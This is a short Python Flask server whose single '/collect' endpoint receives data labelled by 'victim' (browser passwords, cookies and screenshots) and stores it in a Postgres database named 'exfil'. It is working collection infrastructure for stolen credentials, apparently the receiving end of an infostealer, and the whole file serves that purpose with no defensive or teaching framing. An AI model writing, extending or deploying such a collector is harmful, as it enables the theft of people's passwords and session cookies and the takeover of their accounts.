from flask import Flask, jsonify, request
import psycopg2
import psycopg2.extras

app = Flask(__name__)

@app.route('/collect', methods=['POST'])
def collect():
    data = request.get_json(silent=True)
    if not isinstance(data, dict):
        return jsonify({'status': 'error', 'message': 'invalid JSON'}), 400

    victim = data.get('victim', 'unknown')
    capture_type = data.get('type', '')

    try:
        conn = psycopg2.connect(host='localhost', database='exfil', user='postgres', password='exfil123')
        cur = conn.cursor()

        if capture_type == 'browser_data':
            passwords = data.get('passwords', '{}')
            cookies = data.get('cookies', '{}')
            screenshot = data.get('screenshot', '')

            cur.execute("""
                INSERT INTO captures (victim, type, passwords, cookies, screenshot, ts)
                VALUES (%s, %s, %s, %s, %s, NOW())
                RETURNING id
            """, (victim, capture_type, psycopg2.extras.Json(passwords),
                  psycopg2.extras.Json(cookies), screenshot))

            capture_id = cur.fetchone()[0]
            conn.commit()
            cur.close()
            conn.close()
            return jsonify({'status': 'ok', 'id': capture_id})

        conn.close()
        return jsonify({'status': 'error', 'message': 'unsupported type'}), 400
    except psycopg2.Error as exc:
        app.logger.exception("Database error")
        return jsonify({'status': 'error', 'message': 'database error'}), 500
    except Exception:
        app.logger.exception("Unexpected collector error")
        return jsonify({'status': 'error', 'message': 'internal error'}), 500


if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8443, debug=False)
